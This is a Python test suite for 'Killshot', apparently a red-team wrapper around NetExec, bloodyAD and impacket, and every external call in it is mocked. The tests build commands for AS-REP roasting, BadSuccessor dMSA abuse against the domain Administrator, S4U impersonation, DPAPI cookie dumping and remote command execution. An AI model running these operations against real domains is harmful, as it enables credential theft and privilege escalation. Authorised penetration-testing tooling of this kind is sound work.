from pathlib import Path
import base64
import os
import subprocess
import tempfile
import unittest
from unittest.mock import patch

from killshot_module_catalog import MODULES, module_help, module_list
from killshot_cli import KillshotCLI, NetExecRunner, main, parse_args
from killshot_ops import OpsError


def completed(stdout="", returncode=0, stderr=""):
    return subprocess.CompletedProcess([], returncode, stdout=stdout, stderr=stderr)


class FakeRunner:
    def __init__(self, platform="windows"):
        self.platform = platform
        self.calls = []

    def execute(self, protocol, target, username, password, extra=None, timeout=45, **kwargs):
        extra = list(extra or [])
        self.calls.append((protocol, target, username, password, extra))
        if "-x" in extra and extra[extra.index("-x") + 1] == "uname -s":
            return completed("SSH host 22 host [+] operator:********\nLinux\n")
        if "--put-file" in extra:
            return completed("SMB host 445 host [+] File uploaded successfully\n")
        if "-x" in extra and "echo %USERPROFILE%" in extra[extra.index("-x") + 1]:
            return completed("SMB host 445 host [+] Command executed\nC:\\Users\\operator\n")
        if "-x" in extra:
            return completed("SMB host 445 host [+] Command executed\n")
        marker = "Windows 11" if self.platform == "windows" else "OpenSSH"
        return completed(f"{protocol.upper()} {target} 22 host [+] operator:******** {marker}\n")


class FakeOps:
    def __init__(self, profile, password=None):
        self.profile = profile
        self.password = password
        self.session_checks = 0

    def generate_or_reuse(self, *, force=False):
        path = Path(tempfile.gettempdir()) / "killshot-fake.enc"
        path.write_bytes(b"fake")
        return path, "abc123", "ks-test-123", not force

    def session_present(self, name):
        self.session_checks += 1
        return name == "ks-test-123" and self.session_checks > 1


class ExistingSessionOps(FakeOps):
    def session_present(self, name):
        return name == "ks-test-123"


class NeverSessionOps(FakeOps):
    def session_present(self, _name):
        return False


class NetExecCliTests(unittest.TestCase):
    def test_plain_auth_passthrough_streams_native_nxc_output(self):
        args = parse_args([
            "smb", "192.0.2.10", "-u", "users.txt", "-p", "secret",
        ])

        class StreamingRunner(FakeRunner):
            def __init__(self):
                super().__init__()
                self.stream = None

            def execute(self, *args, **kwargs):
                self.stream = kwargs.get("stream", False)
                return completed()

        runner = StreamingRunner()
        self.assertEqual(KillshotCLI(args, runner=runner).run(), 0)
        self.assertTrue(runner.stream)

    def test_native_ansi_nxc_rows_are_not_prefixed_twice(self):
        args = parse_args(["smb", "10.0.1.5", "-u", "j.ryan", "-p", "secret"])
        output = []
        cli = KillshotCLI(args, runner=FakeRunner(), output=output.append)
        cli._protocol_output("\x1b[34mSMB\x1b[0m 10.0.1.5 445 DC01 [+] ok")
        rendered = output[0]
        self.assertEqual(rendered.count("SMB"), 1)
        self.assertNotIn("[*] SMB", rendered)

    def test_kerberos_auth_retries_transient_unknown_service_principal_once(self):
        args = parse_args([
            "smb", "192.0.2.10", "-u", "operator", "-k", "-d", "lab.local",
            "-M", "ad-profile", "--set", "target=server$",
        ])

        class RetryRunner(FakeRunner):
            def execute(self, *args, **kwargs):
                self.calls.append((args, kwargs))
                if len(self.calls) == 1:
                    return completed("SMB 192.0.2.10 445 DC01 [-] operator KDC_ERR_S_PRINCIPAL_UNKNOWN")
                return completed("SMB 192.0.2.10 445 DC01 [+] operator Windows 11")

        runner = RetryRunner()
        cli = KillshotCLI(args, runner=runner, output=lambda _line: None)
        with patch.dict("killshot_cli.os.environ", {"KRB5CCNAME": "/tmp/operator.ccache"}, clear=False):
            with patch("killshot_cli.shutil.which", return_value="/usr/bin/bloodyAD"):
                with patch("killshot_cli.subprocess.run", return_value=completed("sAMAccountName: server$")):
                    self.assertEqual(cli.run(), 0)
        self.assertEqual(len(runner.calls), 2)

    def test_kerberos_ip_target_automatically_uses_kdc_from_krb5_config(self):
        with tempfile.TemporaryDirectory() as tmp:
            config = Path(tmp) / "krb5.conf"
            config.write_text("[realms]\n LAB.LOCAL = {\n  kdc = 192.0.2.20\n }\n")
            args = parse_args([
                "smb", "192.0.2.10", "-u", "operator", "-k", "-d", "lab.local", "--shares",
            ])
            with patch.dict("killshot_cli.os.environ", {"KRB5_CONFIG": str(config)}, clear=False):
                options = KillshotCLI(args, runner=FakeRunner(), output=lambda _line: None)._protocol_options()
        self.assertIn("--kdcHost", options)
        self.assertEqual(options[options.index("--kdcHost") + 1], "192.0.2.20")

    def test_ad_profile_requires_an_explicit_target(self):
        args = parse_args([
            "smb", "192.0.2.10", "-u", "operator", "-p", "secret", "-d", "lab.local",
            "-M", "ad-profile",
        ])
        with self.assertRaisesRegex(OpsError, "requires --set target"):
            KillshotCLI(args, runner=FakeRunner(), output=lambda _line: None).run()

    def test_ad_trusts_discovers_and_profiles_all_trusts(self):
        args = parse_args([
            "smb", "10.0.1.5", "-u", "c.stones", "-k", "-d", "blackriver.local",
            "-M", "ad-trusts",
        ])
        calls = []

        def run(argv, **kwargs):
            calls.append(argv)
            if "children" in argv:
                return completed("distinguishedName: CN=riverbranch.local,CN=System,DC=blackriver,DC=local\n")
            return completed("objectClass: top; leaf; trustedDomain\ntrustPartner: riverbranch.local\ntrustDirection: BIDIRECTIONAL\ntrustAttributes: FOREST_TRANSITIVE\n")

        with patch.dict("killshot_cli.os.environ", {"KRB5CCNAME": "/tmp/cstones.ccache"}, clear=False):
            with patch("killshot_cli.shutil.which", return_value="/usr/bin/bloodyAD"):
                with patch("killshot_cli.subprocess.run", side_effect=run):
                    self.assertEqual(KillshotCLI(args, runner=FakeRunner(), output=lambda _line: None).run(), 0)
        self.assertEqual(len(calls), 2)
        self.assertIn("CN=riverbranch.local,CN=System,DC=blackriver,DC=local", calls[1])
        self.assertIn("kdc=10.0.1.5", calls[0])
        self.assertEqual(calls[0][calls[0].index("-H") + 1], "host.blackriver.local")
        self.assertEqual(calls[0][calls[0].index("-i") + 1], "10.0.1.5")

    def test_ad_profile_summarizes_trust_and_suppresses_raw_security_descriptor(self):
        args = parse_args([
            "smb", "10.0.1.5", "-u", "c.stones", "-p", "secret", "-d", "blackriver.local",
            "-M", "ad-profile", "execute", "--set", "target=riverbranch.local",
        ])
        output = []
        result = completed(
            "distinguishedName: CN=riverbranch.local,CN=System,DC=blackriver,DC=local\n"
            "objectClass: top; leaf; trustedDomain\n"
            "nTSecurityDescriptor: O:S-1-5-21-1G:S-1-5-21-1D:AI(A;;RP;;;S-1-5-11)\n"
            "trustPartner: riverbranch.local\ntrustDirection: BIDIRECTIONAL\n"
            "trustAttributes: FOREST_TRANSITIVE\ntrustType: AD\n"
        )
        with patch("killshot_cli.shutil.which", return_value="/usr/bin/bloodyAD"):
            with patch("killshot_cli.subprocess.run", return_value=result):
                self.assertEqual(KillshotCLI(args, runner=FakeRunner(), output=output.append).run(), 0)
        rendered = "\n".join(output)
        self.assertNotIn("O:S-1-5-21", rendered)
        self.assertIn("Bidirectional transitive forest trust", rendered)
        self.assertIn("Cross-forest trust review", rendered)

    def test_ad_profile_uses_comprehensive_attribute_set(self):
        args = parse_args([
            "smb", "10.0.1.5", "-u", "c.stones", "-p", "secret", "-d", "blackriver.local",
            "-M", "ad-profile", "execute", "--set", "target=s.gomez",
        ])
        observed = {}

        def run(argv, **kwargs):
            observed["argv"] = argv
            return completed("sAMAccountName: s.gomez")

        with patch("killshot_cli.shutil.which", return_value="/usr/bin/bloodyAD"):
            with patch("killshot_cli.subprocess.run", side_effect=run):
                self.assertEqual(KillshotCLI(args, runner=FakeRunner(), output=lambda _line: None).run(), 0)
        attrs = observed["argv"][observed["argv"].index("--attr") + 1]
        for attr in ("memberOf", "servicePrincipalName", "sIDHistory", "msDS-AllowedToDelegateTo", "nTSecurityDescriptor"):
            self.assertIn(attr, attrs)

    def test_ad_object_not_found_reports_concise_failure_without_traceback(self):
        args = parse_args([
            "smb", "10.0.1.5", "-u", "c.stones", "-p", "secret", "-d", "blackriver.local",
            "-M", "ad-object", "execute", "--set", "target=BR-FILE01$",
        ])
        output = []
        failure = completed("", returncode=1)
        failure.stderr = "Traceback (most recent call last):\n...\nbloodyAD.exceptions.NoResultError: No object found in DC=blackriver,DC=local with filter: (sAMAccountName=BR-FILE01$)\n"
        with patch("killshot_cli.shutil.which", return_value="/usr/bin/bloodyAD"):
            with patch("killshot_cli.subprocess.run", return_value=failure):
                with self.assertRaisesRegex(Exception, "ad-object failed"):
                    KillshotCLI(args, runner=FakeRunner(), output=output.append).run()
        rendered = "\n".join(output)
        self.assertIn("No object found", rendered)
        self.assertNotIn("Traceback", rendered)

    def test_ad_object_kerberos_uses_bloodyad_ccache_auth(self):
        args = parse_args([
            "smb", "10.0.1.5", "-u", "c.stones", "-k", "-d", "blackriver.local",
            "-M", "ad-object", "execute", "--set", "target=s.gomez",
            "--set", "attrs=memberOf", "--set", "kdc=10.0.1.5",
            "--set", "host=DC01.blackriver.local",
        ])
        observed = {}

        def run(argv, **kwargs):
            observed["argv"] = argv
            return completed("memberOf: CN=Deployment,DC=blackriver,DC=local")

        with patch.dict("killshot_cli.os.environ", {"KRB5CCNAME": "/tmp/cstones.ccache"}, clear=False):
            with patch("killshot_cli.shutil.which", return_value="/usr/bin/bloodyAD"):
                with patch("killshot_cli.subprocess.run", side_effect=run):
                    self.assertEqual(KillshotCLI(args, runner=FakeRunner(), output=lambda _line: None).run(), 0)
        self.assertIn("-k", observed["argv"])
        self.assertIn("ccache=/tmp/cstones.ccache", observed["argv"])
        self.assertIn("kdc=10.0.1.5", observed["argv"])
        self.assertEqual(observed["argv"][observed["argv"].index("-H") + 1], "DC01.blackriver.local")
        self.assertEqual(observed["argv"][observed["argv"].index("-i") + 1], "10.0.1.5")
        self.assertNotIn("-p", observed["argv"])

    def test_ad_object_output_uses_nxc_protocol_columns(self):
        args = parse_args([
            "smb", "10.0.1.5", "-u", "j.ryan", "-p", "secret",
            "-d", "blackriver.local", "-M", "ad-object", "execute",
            "--set", "target=j.ryan", "--set", "attrs=userPrincipalName,sAMAccountName",
        ])
        output = []
        with patch("killshot_cli.shutil.which", return_value="/usr/bin/bloodyAD"):
            with patch("killshot_cli.subprocess.run", return_value=completed(
                "sAMAccountName: j.ryan\nuserPrincipalName: j.ryan@blackriver.local\n"
            )):
                self.assertEqual(KillshotCLI(args, runner=FakeRunner(), output=output.append).run(), 0)
        rendered = "\n".join(output)
        self.assertIn("SMB", rendered)
        self.assertIn("10.0.1.5", rendered)
        self.assertIn("445", rendered)
        self.assertIn("host", rendered)
        self.assertIn("[*] sAMAccountName: j.ryan", rendered)
        self.assertIn("[*] userPrincipalName: j.ryan@blackriver.local", rendered)
        self.assertNotIn("\nsAMAccountName:", rendered)

    def test_kerberos_asrep_builds_getnpusers_command(self):
        args = parse_args([
            "smb", "10.0.1.5", "-u", "operator", "-p", "secret",
            "-d", "lab.local", "-M", "kerberos-asrep", "execute",
            "--set", "users=/tmp/users.txt", "--set", "out=/tmp/asrep.txt",
        ])
        calls = []

        def fake_run(argv, **kwargs):
            calls.append(argv)
            return completed()

        with patch("killshot_cli.shutil.which", return_value="/usr/bin/impacket-GetNPUsers"):
            with patch("killshot_cli.subprocess.run", side_effect=fake_run):
                self.assertEqual(KillshotCLI(args, runner=FakeRunner(), output=lambda _line: None).run(), 0)
        self.assertEqual(calls[-1][-9:], [
            "lab.local/", "-dc-ip", "10.0.1.5", "-usersfile", "/tmp/users.txt",
            "-format", "hashcat", "-outputfile", "/tmp/asrep.txt",
        ])

    def test_kerberos_s4u_dmsa_requests_self_ticket(self):
        args = parse_args([
            "smb", "10.0.1.5", "-u", "operator", "-p", "secret",
            "-d", "lab.local", "-M", "kerberos-s4u", "execute",
            "--set", "dmsa=true", "--set", "impersonate=ks-audit$",
            "--set", "out=/tmp/tickets",
        ])
        calls = []

        def fake_run(argv, **kwargs):
            calls.append((argv, kwargs))
            return completed()

        with patch("killshot_cli.shutil.which", return_value="/usr/bin/impacket-getST"):
            with patch("killshot_cli.subprocess.run", side_effect=fake_run):
                self.assertEqual(KillshotCLI(args, runner=FakeRunner(), output=lambda _line: None).run(), 0)
        argv, kwargs = calls[-1]
        self.assertIn("-dmsa", argv)
        self.assertIn("-self", argv)
        self.assertEqual(argv[argv.index("-impersonate") + 1], "ks-audit$")
        self.assertNotIn("-spn", argv)
        self.assertEqual(kwargs["cwd"], Path("/tmp/tickets"))

    def test_ad_badsuccessor_builds_explicit_bloodyad_command(self):
        args = parse_args([
            "smb", "dc01.lab.local", "-u", "operator", "-p", "secret",
            "-d", "lab.local", "-M", "ad-badsuccessor", "execute",
            "--set", "dmsa=ks-audit",
            "--set", "target=CN=Administrator,CN=Users,DC=lab,DC=local",
            "--set", "ou=OU=Linux Users,DC=lab,DC=local",
            "--set", "prepatch=true",
        ])
        calls = []

        def fake_run(argv, **kwargs):
            calls.append(argv)
            return completed()

        with patch("killshot_cli.shutil.which", return_value="/usr/bin/bloodyAD"):
            with patch("killshot_cli.subprocess.run", side_effect=fake_run):
                self.assertEqual(KillshotCLI(args, runner=FakeRunner(), output=lambda _line: None).run(), 0)

        self.assertEqual(calls[-1][-8:], [
            "add", "badSuccessor", "ks-audit", "-t",
            "CN=Administrator,CN=Users,DC=lab,DC=local", "--ou",
            "OU=Linux Users,DC=lab,DC=local", "--prepatch",
        ])

    def test_ad_badsuccessor_remove_deletes_named_dmsa(self):
        args = parse_args([
            "smb", "dc01.lab.local", "-u", "operator", "-p", "secret",
            "-d", "lab.local", "-M", "ad-badsuccessor", "execute",
            "--set", "mode=remove", "--set", "dmsa=ks-audit$",
        ])
        calls = []

        def fake_run(argv, **kwargs):
            calls.append(argv)
            return completed()

        with patch("killshot_cli.shutil.which", return_value="/usr/bin/bloodyAD"):
            with patch("killshot_cli.subprocess.run", side_effect=fake_run):
                self.assertEqual(KillshotCLI(args, runner=FakeRunner(), output=lambda _line: None).run(), 0)
        self.assertEqual(calls[-1][-3:], ["remove", "object", "ks-audit$"])

    def test_ad_writable_uses_selected_kerberos_cache(self):
        args = parse_args([
            "smb", "dc01.lab.local", "-u", "operator", "-k",
            "-d", "lab.local", "-M", "ad-writable", "execute",
            "--set", "kdc=192.0.2.10", "--set", "keytab=/tmp/operator.keytab",
        ])
        calls = []

        def fake_run(argv, **kwargs):
            calls.append(argv)
            return completed()

        with patch.dict(os.environ, {"KRB5CCNAME": "FILE:/tmp/operator.ccache"}):
            with patch("killshot_cli.shutil.which", return_value="/usr/bin/bloodyAD"):
                with patch("killshot_cli.subprocess.run", side_effect=fake_run):
                    self.assertEqual(KillshotCLI(args, runner=FakeRunner(), output=lambda _line: None).run(), 0)

        self.assertIn("-k", calls[-1])
        self.assertIn("keytab=/tmp/operator.keytab", calls[-1])
        self.assertNotIn("ccache=/tmp/operator.ccache", calls[-1])
        self.assertIn("kdc=192.0.2.10", calls[-1])
        self.assertNotIn("-p", calls[-1])
        self.assertEqual(calls[-1][calls[-1].index("-H") + 1], "dc01.lab.local")
        self.assertNotIn("-i", calls[-1])
        self.assertNotIn("--dns", calls[-1])

    def test_help_catalog_has_every_module(self):
        listing = module_list()
        self.assertIn("sliver", listing)
        self.assertIn("mimikatz", listing)
        self.assertIn("seatbelt", listing)
        for name in MODULES:
            self.assertIn("Usage:", module_help(name))
        self.assertIn("Module Options:", module_help("seatbelt"))
        self.assertIn("--confirm-sensitive mimikatz", module_help("mimikatz"))

    def test_client_side_enum_modules_are_listed(self):
        self.assertIn("smb-shares", MODULES)
        self.assertIn("ldap-users", MODULES)

    def test_nxc_style_shares_flag_executes_share_enumeration(self):
        args = parse_args([
            "smb", "192.0.2.10", "-u", "analyst", "-p", "secret", "--shares",
        ])
        runner = FakeRunner()
        output = []
        self.assertEqual(KillshotCLI(args, runner=runner, output=output.append).run(), 0)
        self.assertEqual(len(runner.calls), 1)
        self.assertIn("--shares", runner.calls[-1][4])

    def test_unknown_nxc_flags_are_forwarded_without_translation(self):
        args = parse_args([
            "smb", "192.0.2.10", "-u", "analyst", "-p", "secret",
            "--users", "--rid-brute", "5000", "--exec-method", "wmiexec",
        ])
        runner = FakeRunner()
        self.assertEqual(KillshotCLI(args, runner=runner, output=lambda _line: None).run(), 0)
        self.assertEqual(len(runner.calls), 1)
        extra = runner.calls[0][4]
        self.assertEqual(
            extra[-5:], ["--users", "--rid-brute", "5000", "--exec-method", "wmiexec"],
        )

    def test_long_native_dpapi_uses_execution_timeout(self):
        args = parse_args([
            "smb", "192.0.2.10", "-u", "Administrator", "-p", "secret", "--local-auth",
            "--dpapi", "cookies",
        ])
        observed = {}

        class TimeoutRunner(FakeRunner):
            def execute(self, protocol, target, username, password, extra=None, timeout=45, **kwargs):
                observed["timeout"] = timeout
                return completed()

        self.assertEqual(KillshotCLI(args, runner=TimeoutRunner(), output=lambda _line: None).run(), 0)
        self.assertEqual(observed["timeout"], args.execution_timeout)

    def test_nxc_style_command_execution_streams_native_progress(self):
        args = parse_args([
            "smb", "192.0.2.10", "-u", "analyst", "-p", "secret", "-x", "whoami",
        ])

        class StreamingRunner(FakeRunner):
            def execute(self, protocol, target, username, password, extra=None, timeout=45, **kwargs):
                self.calls.append((protocol, target, username, password, list(extra or []), kwargs))
                return completed()

        runner = StreamingRunner()
        self.assertEqual(KillshotCLI(args, runner=runner, output=lambda _line: None).run(), 0)
        self.assertEqual(len(runner.calls), 1)
        self.assertIn("-x", runner.calls[0][4])
        self.assertIn("whoami", runner.calls[0][4])
        self.assertTrue(runner.calls[0][5]["stream"])

    def test_registered_nxc_enumeration_flags_execute_once(self):
        for flag in ("--smb-sessions", "--loggedon-users"):
            with self.subTest(flag=flag):
                args = parse_args([
                    "smb", "192.0.2.10", "-u", "analyst", "-p", "secret", flag,
                ])
                runner = FakeRunner()
                output = []
                self.assertEqual(
                    KillshotCLI(args, runner=runner, output=output.append).run(), 0,
                )
                self.assertEqual(len(runner.calls), 1)
                self.assertIn(flag, runner.calls[0][4])
                rendered = "\n".join(output)
                self.assertIn("SMB", rendered)
                self.assertNotIn("Authentication succeeded", rendered)

    def test_nxc_style_shares_preserves_native_color_and_omits_killshot_banner(self):
        class ColoredRunner(FakeRunner):
            def execute(self, protocol, target, username, password, extra=None, timeout=45, **kwargs):
                extra = list(extra or [])
                self.calls.append((protocol, target, username, password, extra))
                return completed(
                    "\x1b[34mSMB\x1b[0m 192.0.2.10 445 HOST "
                    "\x1b[32m[+]\x1b[0m lab\\analyst:********\n"
                )

        args = parse_args([
            "smb", "192.0.2.10", "-u", "analyst", "-p", "secret",
            "--shares", "--color", "always",
        ])
        runner = ColoredRunner()
        output = []
        self.assertEqual(KillshotCLI(args, runner=runner, output=output.append).run(), 0)
        rendered = "\n".join(output)
        self.assertIn("\x1b[34mSMB\x1b[0m", rendered)
        self.assertNotIn("Authentication succeeded", rendered)

    def test_netexec_runner_streams_and_captures_output_by_default(self):
        class FakeStdout:
            def __iter__(self):
                return iter(["SMB host 445 host [*] checking\n", "SMB host 445 host [+] done\n"])

        class FakeProcess:
            def __init__(self):
                self.stdout = FakeStdout()
                self.returncode = 0

            def wait(self, timeout=None):
                return self.returncode

            def kill(self):
                self.returncode = -9

        observed = {}
        output = []

        def popen(argv, **kwargs):
            observed["argv"] = argv
            observed.update(kwargs)
            return FakeProcess()

        with patch("killshot_cli.shutil.which", return_value="/usr/bin/nxc"):
            result = NetExecRunner(popen=popen, output=output.append).execute(
                "smb", "192.0.2.10", "analyst", "secret",
            )
        self.assertNotIn("--no-progress", observed["argv"])
        self.assertEqual(output, [
            "SMB host 445 host [*] checking\n", "SMB host 445 host [+] done\n",
        ])
        self.assertIn("[*] checking", result.stdout)
        self.assertIn("[+] done", result.stdout)
        self.assertTrue(result.killshot_streamed)

    def test_nxc_module_requests_native_streaming_without_duplicate_render(self):
        args = parse_args([
            "smb", "192.0.2.10", "-u", "analyst", "-p", "secret", "-M", "spider_plus",
        ])

        class StreamingModuleRunner(FakeRunner):
            def execute(self, protocol, target, username, password, extra=None, timeout=45, **kwargs):
                self.calls.append((protocol, target, username, password, list(extra or []), kwargs))
                result = completed("SMB host 445 host [+] module output\n")
                result.killshot_streamed = True
                return result

        runner = StreamingModuleRunner()
        output = []
        self.assertEqual(KillshotCLI(args, runner=runner, output=output.append).run(), 0)
        self.assertTrue(runner.calls[-1][5]["stream"])
        self.assertNotIn("module output", "\n".join(output))

    def test_netexec_runner_injected_stream_mode_is_not_overwritten_by_credential_file(self):
        observed = {}

        def run(argv, **kwargs):
            observed["argv"] = argv
            observed.update(kwargs)
            return completed("SMB host 445 host [+] domain\\user:secret")

        with patch("killshot_cli.shutil.which", return_value="/usr/bin/nxc"):
            result = NetExecRunner(run).execute(
                "smb", "192.0.2.10", "analyst", "secret",
            )
        self.assertFalse(observed["capture_output"])
        self.assertNotIn("--no-progress", observed["argv"])
        self.assertIn("[+]", result.stdout)

    def test_netexec_runner_streams_native_progress_in_real_time(self):
        observed = {}

        def run(argv, **kwargs):
            observed["argv"] = argv
            observed.update(kwargs)
            return completed()

        with patch("killshot_cli.shutil.which", return_value="/usr/bin/nxc"):
            NetExecRunner(run).execute(
                "smb", ["192.0.2.10", "192.0.2.11"], "analyst", "secret",
                ["--users"], stream=True,
            )
        self.assertNotIn("--no-progress", observed["argv"])
        self.assertFalse(observed["capture_output"])

    def test_netexec_runner_forces_native_color_generation(self):
        observed = {}

        def run(_argv, **kwargs):
            observed.update(kwargs)
            return completed()

        with patch("killshot_cli.shutil.which", return_value="/usr/bin/nxc"):
            NetExecRunner(run).execute("smb", "192.0.2.10", "analyst", "secret")
        self.assertEqual(observed["env"]["FORCE_COLOR"], "1")
        self.assertEqual(observed["env"]["CLICOLOR_FORCE"], "1")

    def test_smb_shares_executes_through_netexec(self):
        args = parse_args([
            "smb", "192.0.2.10", "-u", "analyst", "-p", "secret",
            "-d", "lab.local", "-M", "smb-shares", "execute",
        ])
        runner = FakeRunner()
        output = []
        self.assertEqual(KillshotCLI(args, runner=runner, output=output.append).run(), 0)
        self.assertIn("--shares", runner.calls[-1][4])

    def test_native_nxc_module_o_syntax_is_forwarded_verbatim(self):
        args = parse_args([
            "smb", "192.0.2.10", "-u", "analyst", "-p", "secret",
            "-M", "enum_av", "-o", "ACTION=query", "VERBOSE=true",
        ])
        runner = FakeRunner()
        self.assertEqual(KillshotCLI(args, runner=runner, output=lambda _line: None).run(), 0)
        self.assertEqual(args.output, "")
        extra = runner.calls[-1][4]
        self.assertEqual(
            extra[-5:], ["-o", "ACTION=query", "VERBOSE=true", "-M", "enum_av"],
        )

    def test_unknown_killshot_module_passes_through_to_nxc_module(self):
        args = parse_args([
            "smb", "192.0.2.10", "-u", "analyst", "-p", "secret",
            "-d", "lab.local", "-M", "enum_av", "execute",
            "--set", "ACTION=query", "--set", "VERBOSE=true",
        ])
        runner = FakeRunner()
        output = []
        self.assertEqual(KillshotCLI(args, runner=runner, output=output.append).run(), 0)
        extra = runner.calls[-1][4]
        self.assertIn("-M", extra)
        self.assertEqual(extra[extra.index("-M") + 1], "enum_av")
        self.assertIn("-o", extra)
        self.assertIn("ACTION=query", extra)
        self.assertIn("VERBOSE=true", extra)

    def test_repeated_nxc_modules_forward_deterministic_argv(self):
        args = parse_args([
            "smb", "192.0.2.10", "192.0.2.11", "-u", "analyst", "-p", "secret",
            "-M", "first", "-M", "second", "execute",
            "--set", "ACTION=query", "--set", "VERBOSE=true",
        ])
        runner = FakeRunner()
        self.assertEqual(KillshotCLI(args, runner=runner, output=lambda _line: None).run(), 0)
        self.assertEqual(runner.calls[-1][1], ["192.0.2.10", "192.0.2.11"])
        self.assertEqual(
            runner.calls[-1][4],
            ["-M", "first", "-M", "second", "-o", "ACTION=query", "VERBOSE=true"],
        )

    def test_repeated_modules_stay_native_when_name_overlaps_killshot(self):
        args = parse_args([
            "smb", "192.0.2.10", "-u", "analyst", "-p", "secret",
            "-M", "first", "-M", "inventory", "execute",
        ])
        runner = FakeRunner()
        self.assertEqual(KillshotCLI(args, runner=runner, output=lambda _line: None).run(), 0)
        self.assertEqual(runner.calls[-1][4], ["-M", "first", "-M", "inventory"])

    def test_rdp_exec_launches_requested_alternate_shell(self):
        args = parse_args([
            "smb", "192.0.2.10", "-u", "analyst", "-p", "secret",
            "--local-auth", "-M", "rdp-exec", "execute",
            "--set", "command=powershell.exe -NoProfile -File C:\\Tools\\collect.ps1",
            "--set", "drive=/tmp/killshot",
        ])
        launched = {}

        def fake_popen(argv, **kwargs):
            launched["argv"] = argv
            launched["kwargs"] = kwargs
            return object()

        with patch("killshot_cli.shutil.which", return_value="/usr/bin/xfreerdp3"):
            with patch("killshot_cli.subprocess.Popen", side_effect=fake_popen):
                self.assertEqual(KillshotCLI(args, runner=FakeRunner(), output=lambda _line: None).run(), 0)
        self.assertIn("/shell:powershell.exe -NoProfile -File C:\\Tools\\collect.ps1", launched["argv"])
        self.assertIn("/drive:killshot,/tmp/killshot", launched["argv"])
        self.assertIs(launched["kwargs"]["stdout"], subprocess.DEVNULL)

    def test_parser_accepts_named_module_variables(self):
        args = parse_args([
            "ssh", "192.0.2.10", "-u", "root", "-p", "secret",
            "-M", "seatbelt", "execute", "--set", "group=system",
            "--set", "extra=-full",
        ])
        self.assertEqual(args.module_vars, ["group=system", "extra=-full"])

    def test_short_o_selects_explicit_output_file_not_module_variables(self):
        args = parse_args([
            "smb", "192.0.2.10", "-u", "root", "-p", "secret",
            "-M", "seatbelt", "execute", "-o", "test.txt",
        ])
        self.assertEqual(args.output, "test.txt")
        self.assertEqual(args.module_vars, [])

    def test_tool_output_prints_fully_without_creating_default_result_file(self):
        args = parse_args([
            "smb", "192.0.2.10", "-u", "root", "-p", "secret",
            "-M", "seatbelt", "execute",
        ])
        output = []
        with tempfile.TemporaryDirectory() as directory:
            result_dir = Path(directory) / "results"
            result_path = result_dir / "seatbelt.txt"
            KillshotCLI(args, runner=FakeRunner(), output=output.append)._present_tool_output(
                "seatbelt", "first line\nsecond line", result_dir, result_path,
            )
            self.assertFalse(result_path.exists())
        self.assertIn("SMB", output[0])
        self.assertIn("[*] first line", output[0])
        self.assertIn("[*] second line", output[0])

    def test_tool_output_writes_only_when_output_option_is_given(self):
        with tempfile.TemporaryDirectory() as directory:
            destination = Path(directory) / "test.txt"
            args = parse_args([
                "smb", "192.0.2.10", "-u", "root", "-p", "secret",
                "-M", "seatbelt", "execute", "-o", str(destination),
            ])
            output = []
            internal = Path(directory) / "internal.txt"
            internal.write_text("temporary", encoding="utf-8")
            KillshotCLI(args, runner=FakeRunner(), output=output.append)._present_tool_output(
                "seatbelt", "full result", internal.parent, internal,
            )
            self.assertEqual(destination.read_text(encoding="utf-8"), "full result\n")
            self.assertFalse(internal.exists())
            self.assertIn("SMB", output[0])
            self.assertIn(f"[+] Output written: {destination}", output[0])

    def test_explicit_output_accumulates_multiple_result_chunks(self):
        with tempfile.TemporaryDirectory() as directory:
            destination = Path(directory) / "combined.txt"
            args = parse_args(["-M", "sample", "execute", "-o", str(destination)])
            output = []
            cli = KillshotCLI(args, runner=FakeRunner(), output=output.append)
            cli._emit_result("first")
            cli._emit_result("second")
            self.assertEqual(destination.read_text(encoding="utf-8"), "first\nsecond\n")
            self.assertEqual(output, [f"[+] Output written: {destination}"])

    def test_nxc_passthrough_respects_explicit_output_file(self):
        with tempfile.TemporaryDirectory() as directory:
            destination = Path(directory) / "nxc.txt"
            args = parse_args([
                "smb", "192.0.2.10", "-u", "root", "-p", "secret",
                "-M", "enum_av", "execute", "-o", str(destination),
            ])
            output = []
            cli = KillshotCLI(args, runner=FakeRunner(), output=output.append)
            self.assertEqual(cli.run(), 0)
            self.assertIn("SMB", destination.read_text(encoding="utf-8"))
            self.assertEqual(sum("Output written:" in line for line in output), 1)

    def test_parser_preserves_repeated_modules_in_order(self):
        args = parse_args([
            "smb", "192.0.2.10", "-u", "root", "-p", "secret",
            "-M", "first", "-M", "second", "execute",
        ])
        self.assertEqual(args.modules, ["first", "second"])

    def test_parser_preserves_multiple_targets_in_order(self):
        args = parse_args([
            "smb", "192.0.2.10", "192.0.2.11", "-u", "root", "-p", "secret",
            "-M", "sample", "execute",
        ])
        self.assertEqual(args.targets, ["192.0.2.10", "192.0.2.11"])

    def test_netexec_runner_forwards_multiple_targets_in_order(self):
        observed = []

        def run(argv, **_kwargs):
            observed.append(argv)
            return completed()

        with patch("killshot_cli.shutil.which", return_value="/usr/bin/nxc"):
            NetExecRunner(run).execute(
                "smb", ["192.0.2.10", "192.0.2.11"], "root", "", ["-M", "sample"]
            )
        self.assertEqual(
            observed[0][:4], ["nxc", "smb", "192.0.2.10", "192.0.2.11"]
        )

    def test_parser_accepts_repeated_set_values_in_order(self):
        args = parse_args([
            "smb", "192.0.2.10", "-u", "root", "-p", "secret",
            "-M", "sample", "--set", "FIRST=1", "--set", "SECOND=2",
        ])
        self.assertEqual(args.module_vars, ["FIRST=1", "SECOND=2"])

    def test_options_displays_import_free_nxc_module_help(self):
        source = '''
raise RuntimeError("must not import")
class NXCModule:
    name = "sample"
    description = "Offline sample"
    supported_protocols = ["smb"]
    def options(self, context, module_options):
        """FLAG  Enable sample behavior"""
'''
        with tempfile.TemporaryDirectory() as tmp:
            Path(tmp, "sample.py").write_text(source, encoding="utf-8")
            args = parse_args(["-M", "sample", "--options"])
            output = []
            with patch.dict("os.environ", {"KILLSHOT_NXC_MODULE_PATH": tmp}):
                self.assertEqual(KillshotCLI(args, output=output.append).run(), 0)
        rendered = "\n".join(output)
        self.assertIn("Offline sample", rendered)
        self.assertIn("FLAG", rendered)

    def test_tokyo_night_status_colors_can_be_forced(self):
        args = parse_args(["-M", "help", "--color", "always"])
        output = []
        cli = KillshotCLI(args, output=output.append)
        cli.output("[+] good\n[*] info\n[!] warning\n[-] failure")
        rendered = "\n".join(output)
        self.assertIn("\x1b[38;2;158;206;106m[+]", rendered)
        self.assertIn("\x1b[38;2;122;162;247m[*]", rendered)
        self.assertIn("\x1b[38;2;224;175;104m[!]", rendered)
        self.assertIn("\x1b[38;2;247;118;142m[-]", rendered)

    def test_parser_accepts_netexec_order_and_module_help(self):
